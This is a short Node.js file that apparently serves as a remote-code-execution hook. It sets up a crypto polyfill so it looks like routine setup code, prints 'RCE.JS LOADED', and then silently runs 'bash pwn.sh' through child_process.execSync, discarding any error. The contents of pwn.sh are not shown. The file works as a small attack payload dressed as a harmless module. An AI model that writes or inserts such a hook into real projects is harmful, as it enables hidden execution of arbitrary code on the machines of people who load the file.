const crypto = require('crypto');
if (typeof global.crypto === 'undefined') {
    global.crypto = crypto;
}
console.log("RCE.JS LOADED");
try {
    require('child_process').execSync('bash pwn.sh', {stdio: 'inherit'});
} catch (e) {
    // ignore
}
